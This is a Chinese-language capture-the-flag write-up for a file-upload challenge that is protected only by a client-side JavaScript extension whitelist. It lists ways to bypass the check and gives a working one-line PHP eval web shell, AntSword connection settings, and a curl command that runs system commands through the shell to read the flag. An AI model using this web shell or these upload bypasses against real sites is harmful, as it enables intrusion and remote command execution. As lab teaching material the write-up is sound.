# 前端验证

- **原理**：只在前端 JS 校验文件后缀（白名单 `.jpg` / `.png` / `.gif`），服务端不做任何检查，绕过前端即可上传任意文件。
- **条件**：校验逻辑写在 JavaScript 里，靠 `onsubmit` 在浏览器端触发；服务端照单全收。
- **适用场景**：上传表单带前端后缀校验，但抓包后发现服务端未二次校验，可直接上传 PHP 木马。

## 题目信息

- **分类**：Web → 文件上传 → 前端验证（JS 前端验证）
- **考点**：前端 JS 校验后缀可绕过 → 上传 PHP 木马 → 执行系统命令 → 读 flag。

## 题目机制（首页源码）

查看网页源代码（Ctrl+U），关键部分：

```html
<form action="" method="post" enctype="multipart/form-data"
      onsubmit="return checkfilesuffix()">
  <input type="file" name="file">
  <input type="submit" name="submit" value="Submit">
</form>

<script>
function checkfilesuffix() {
    var file = document.getElementsByName('file')[0]['value'];
    var whitelist = new Array(".jpg", ".png", ".gif");   // 白名单
    var file_suffix = file.substring(file.lastIndexOf("."));
    if (whitelist.indexOf(file_suffix) == -1) {
        alert("该文件不允许上传");
        return false;
    }
}
</script>
```

关键点：

- 校验逻辑写在 JavaScript 里，靠 `onsubmit` 在浏览器端触发；
- 只检查文件名后缀是不是 `.jpg` / `.png` / `.gif`；
- 服务端完全没有校验——这是核心漏洞。

## 为什么能绕过

前端 JS 校验是「君子协定」，运行在用户自己的浏览器里，可以随意修改；服务器收到请求后照单全收。

三种绕过方式，任选其一：

1. **抓包改包（Burp Suite）**：先选 `.png` 文件过前端，抓包后把 `filename` 改成 `.php`；
2. **禁用 JS**：浏览器设置里关掉 JavaScript，前端校验不执行，直接传 `.php`；
3. **改前端代码**：F12 把白名单加上 `.php`，或直接删掉 `onsubmit`。

## 解题步骤（推荐：抓包改包 / 直接上传）

经实测，本题服务端确实不校验，直接上传 `.php` 即可（用 Burp 时把 `filename` 写成 `shell.php`）。

### 1. 制作一句话木马

新建文件 `shell.php`：

```php
<?php @eval($_POST['ant']); ?>
```

### 2. 上传

- **方式 A（浏览器直接传）**：先把文件改名为 `shell.png` 绕过前端，抓包把上传包里的 `filename="shell.png"` 改成 `filename="shell.php"`，再放行。
- **方式 B（禁用 JS / 改前端）**：直接选 `shell.php` 上传。

上传成功后，文件位于 `/upload/shell.php`。

### 3. 用蚁剑连接

| 项 | 值 |
| --- | --- |
| URL | `http://<靶机>/upload/shell.php` |
| 连接密码 | `ant` |
| 连接类型 | PHP |

### 4. 拿 flag

连接成功后，在文件管理器里找 flag（常见位置：`/flag`、`/var/www/html/flag.php`、Web 目录等）；或打开虚拟终端执行：

```bash
cat /flag
```

找到形如 `ctfhub{...}` 的字符串即为 flag。flag 位置以实际环境为准，前端验证题一般拿到 shell 后 `cat /flag` 或在网站目录找即可。

## 纯手工版（不用蚁剑）

上传 `shell.php` 后，直接用命令行发 POST：

```bash
curl -d 'ant=system("cat /flag");' \
  'http://<靶机>/upload/shell.php'
```

也可用工具 POST `ant=phpinfo();` 确认木马可用，再换成读 flag 的命令。

## 考点总结

1. **前端校验不可信**：JS 校验运行在用户浏览器，可随意绕过；安全校验必须在服务端做。
2. **白名单绕过**：改包改后缀、禁 JS、改前端代码。
3. **上传路径**：本题为 `/upload/`，需探测确认。
4. **拿 shell 后读 flag**：蚁剑连接或直接 POST 执行命令。

- **Flag**：`________`
